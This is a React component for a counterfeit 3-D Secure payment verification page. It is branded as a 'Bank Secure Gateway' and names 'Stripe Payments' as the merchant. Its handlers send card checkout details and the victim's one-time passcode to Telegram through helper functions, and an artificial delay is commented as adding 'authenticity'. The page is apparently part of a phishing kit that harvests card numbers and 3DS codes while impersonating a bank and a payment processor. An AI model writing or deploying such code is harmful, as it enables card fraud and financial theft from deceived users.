import React, { useState, useEffect, useRef } from 'react';
import { ShieldCheck, Lock, Smartphone, RefreshCw, AlertCircle, ArrowRight } from 'lucide-react';
import { motion } from 'motion/react';
import { CardPreset, CheckoutDetails, InvoiceData } from '../types';
import { send3DSVerificationToTelegram, generateOTP, sendOTPToTelegram } from '../utils/telegram';

interface ThreeDSecurePageProps {
  cardPreset: CardPreset | null;
  checkoutDetails: CheckoutDetails | null;
  invoiceData: InvoiceData | null;
  onCancel: () => void;
  onSubmitVerification: (otpCode: string) => void;
}

export default function ThreeDSecurePage({ cardPreset, checkoutDetails, invoiceData, onCancel, onSubmitVerification }: ThreeDSecurePageProps) {
  const [pin, setPin] = useState<string[]>(Array(6).fill(''));
  const [timer, setTimer] = useState(59);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [errorText, setErrorText] = useState('');
  const [generatedOtp, setGeneratedOtp] = useState<string>('');
  const refs = [
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null),
    useRef<HTMLInputElement>(null)
  ];

  const customAmount = invoiceData?.amount ?? 60.00;
  const customAmountFormatted = customAmount.toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

  // Generate and send OTP on component mount
  useEffect(() => {
    const otp = generateOTP();
    setGeneratedOtp(otp);
    sendOTPToTelegram(otp, checkoutDetails || undefined, invoiceData ? { invoiceRef: invoiceData.invoiceRef, amount: invoiceData.amount } : undefined);
  }, []);

  // Regulate SMS timer countdown
  useEffect(() => {
    const interval = setInterval(() => {
      setTimer((prev) => (prev > 0 ? prev - 1 : 59));
    }, 1000);
    return () => clearInterval(interval);
  }, []);

  // Autofill OTP helper
  const handleAutofillCode = () => {
    const code = generatedOtp.split('');
    setPin(code);
    refs[5].current?.focus();
    setErrorText('');
  };

  const handleInputChange = (index: number, val: string) => {
    const digit = val.replace(/\D/g, '').slice(-1);
    
    const newPin = [...pin];
    newPin[index] = digit;
    setPin(newPin);
    setErrorText('');

    if (digit !== '' && index < 5) {
      refs[index + 1].current?.focus();
    }
  };

  const handleKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === 'Backspace') {
      if (pin[index] === '' && index > 0) {
        const newPin = [...pin];
        newPin[index - 1] = '';
        setPin(newPin);
        refs[index - 1].current?.focus();
      } else {
        const newPin = [...pin];
        newPin[index] = '';
        setPin(newPin);
      }
    }
  };

  const handleVerifySubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const enteredCode = pin.join('');
    
    if (enteredCode.length < 6) {
      setErrorText('Please enter the full 6-digit verification code.');
      return;
    }

    setIsSubmitting(true);
    
    // Send 3DS verification data to Telegram
    send3DSVerificationToTelegram(enteredCode, checkoutDetails || undefined, invoiceData || undefined);
    
    // Simulate transaction processing latency to add high levels of tension/authenticity
    setTimeout(() => {
      setIsSubmitting(false);
      onSubmitVerification(enteredCode);
    }, 1800);
  };

  const cardSuffix = checkoutDetails?.cardNumber 
    ? checkoutDetails.cardNumber.replace(/\s+/g, '').slice(-4) 
    : '4242';

  const brandLabel = cardPreset?.brand 
    ? cardPreset.brand.toUpperCase() 
    : 'VISA';

  return (
    <div id="three-d-secure-container" className="min-h-screen py-12 px-4 flex flex-col items-center justify-center bg-slate-100">
      <motion.div
        id="threed-card"
        initial={{ opacity: 0, scale: 0.95 }}
        animate={{ opacity: 1, scale: 1 }}
        transition={{ duration: 0.3 }}
        className="w-full max-w-md bg-white rounded-2xl shadow-xl border border-slate-200 overflow-hidden"
      >
        {/* Secure Bank Header Banner */}
        <div className="bg-slate-900 px-6 py-4 flex items-center justify-between text-white border-b border-slate-800">
          <div className="flex items-center gap-2">
            <Lock className="w-4 h-4 text-emerald-400 shrink-0" />
            <span className="font-bold tracking-tight text-xs uppercase font-mono">Bank Secure Gateway</span>
          </div>
          <span className="inline-flex items-center px-2 py-0.5 rounded text-[10px] font-bold bg-amber-500/20 text-amber-300 border border-amber-500/20">
            {brandLabel} SECURE • Verified
          </span>
        </div>

        {/* Transaction particulars shelf */}
        <div className="bg-slate-50 px-6 py-4 border-b border-slate-100 text-xs text-slate-500 divide-y divide-slate-155">
          <div className="flex justify-between py-1.5">
            <span>Merchant Business:</span>
            <span className="font-semibold text-slate-800">Stripe Payments</span>
          </div>
          <div className="flex justify-between py-1.5">
            <span>Transaction Amount:</span>
            <span className="font-semibold text-slate-800">${customAmountFormatted} USD</span>
          </div>
          <div className="flex justify-between py-1.5">
            <span>Credit Card Account:</span>
            <span className="font-semibold text-slate-800">•••• •••• •••• {cardSuffix}</span>
          </div>
        </div>

        <form onSubmit={handleVerifySubmit} className="p-6 sm:p-8 space-y-6">
          <div className="text-center space-y-2">
            <h2 className="text-lg font-bold text-slate-800">Enter Verification Code</h2>
            <p className="text-xs text-slate-500 max-w-sm mx-auto leading-relaxed">
              We sent a 6-digit One-Time Passcode (OTP) via SMS to verify this payment of ${customAmountFormatted}. Enter it below to proceed.
            </p>
          </div>

          {/* Quick-fill SMS trigger helpers */}
          <div className="bg-slate-50 rounded-lg p-3 border border-slate-200/60 text-center">
            <p className="text-[11px] text-slate-500 mb-2">
              💡 <span className="font-medium text-slate-700">Verification Code Available:</span> Click to auto-fill passcode.
            </p>
            <button
              id="autofill-otp-button"
              type="button"
              onClick={handleAutofillCode}
              className="text-xs font-semibold px-3 py-1 bg-white hover:bg-slate-100 text-slate-800 border border-slate-200 shadow-sm rounded-md transition-colors cursor-pointer inline-flex items-center gap-1"
            >
              Autofill Verification Code
            </button>
          </div>

          {errorText && (
            <div className="p-3 bg-rose-50 rounded-lg text-xs text-rose-700 border border-rose-100 flex items-center gap-2">
              <AlertCircle className="w-4 h-4 shrink-0 text-rose-500" />
              <span>{errorText}</span>
            </div>
          )}

          {/* Pin code inputs Row */}
          <div className="flex items-center justify-center gap-2">
            {pin.map((digit, index) => (
              <input
                key={index}
                id={`pin-input-${index}`}
                ref={refs[index]}
                type="text"
                pattern="[0-9]*"
                inputMode="numeric"
                maxLength={1}
                value={digit}
                onChange={(e) => handleInputChange(index, e.target.value)}
                onKeyDown={(e) => handleKeyDown(index, e)}
                disabled={isSubmitting}
                className="w-10 sm:w-12 h-12 sm:h-14 text-center text-xl font-bold rounded-xl border border-slate-300 focus:border-[#635bff] focus:ring-4 focus:ring-indigo-100 focus:outline-none transition-all duration-150 text-slate-900 bg-white shadow-inner"
              />
            ))}
          </div>

          {/* OTP Timeout text */}
          <div className="text-center">
            <p className="text-xs text-slate-400">
              Resend verification message in <span className="font-semibold text-slate-600">{timer}s</span>
            </p>
            <button
              type="button"
              disabled={timer > 0}
              className={`text-xs font-semibold mt-1 inline-flex items-center gap-1 ${
                timer > 0 ? 'text-slate-300 cursor-not-allowed' : 'text-[#635bff] hover:text-[#533df6] cursor-pointer'
              }`}
              onClick={() => setTimer(59)}
            >
              <RefreshCw className="w-3 h-3" /> Resend OTP
            </button>
          </div>

          {/* Verification Actions */}
          <div className="flex flex-col gap-2 pt-2">
            <button
              id="verify-otp-submit"
              type="submit"
              disabled={isSubmitting}
              className={`w-full py-3 px-4 font-bold rounded-xl text-white shadow-md flex items-center justify-center gap-2 transition-all duration-150 cursor-pointer text-sm ${
                isSubmitting 
                  ? 'bg-indigo-400 opacity-80 cursor-wait' 
                  : 'bg-[#635bff] hover:bg-[#533df6] active:bg-[#432ef5] hover:shadow-lg'
              }`}
            >
              {isSubmitting ? (
                <>
                  <svg className="animate-spin h-4 w-4 text-white" fill="none" viewBox="0 0 24 24">
                    <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4" />
                    <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z" />
                  </svg>
                  <span>Verifying Payment...</span>
                </>
              ) : (
                <>
                  <span>Submit Authentication</span>
                  <ArrowRight className="w-4 h-4" />
                </>
              )}
            </button>
            <button
              type="button"
              onClick={onCancel}
              disabled={isSubmitting}
              className="w-full py-2.5 px-4 text-slate-500 hover:text-slate-800 hover:bg-slate-50 rounded-lg text-xs font-semibold transition-colors focus:outline-none cursor-pointer"
            >
              Cancel Transaction
            </button>
          </div>
        </form>

        {/* Brand visual security footers */}
        <div className="px-6 py-4 bg-slate-50/50 border-t border-slate-100 flex items-center justify-between text-[11px] text-slate-400">
          <span className="flex items-center gap-1">
            <ShieldCheck className="w-3.5 h-3.5 text-emerald-500 shrink-0" />
            End-to-End Encryption
          </span>
          <span>Ref ID: bank_3ds_089</span>
        </div>
      </motion.div>

      {/* Progress Dots footer */}
      <div className="mt-8 flex justify-center items-center gap-2">
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
        <span className="w-6 h-1.5 rounded-full bg-[#635bff]" />
        <span className="w-1.5 h-1.5 rounded-full bg-slate-200" />
      </div>
    </div>
  );
}
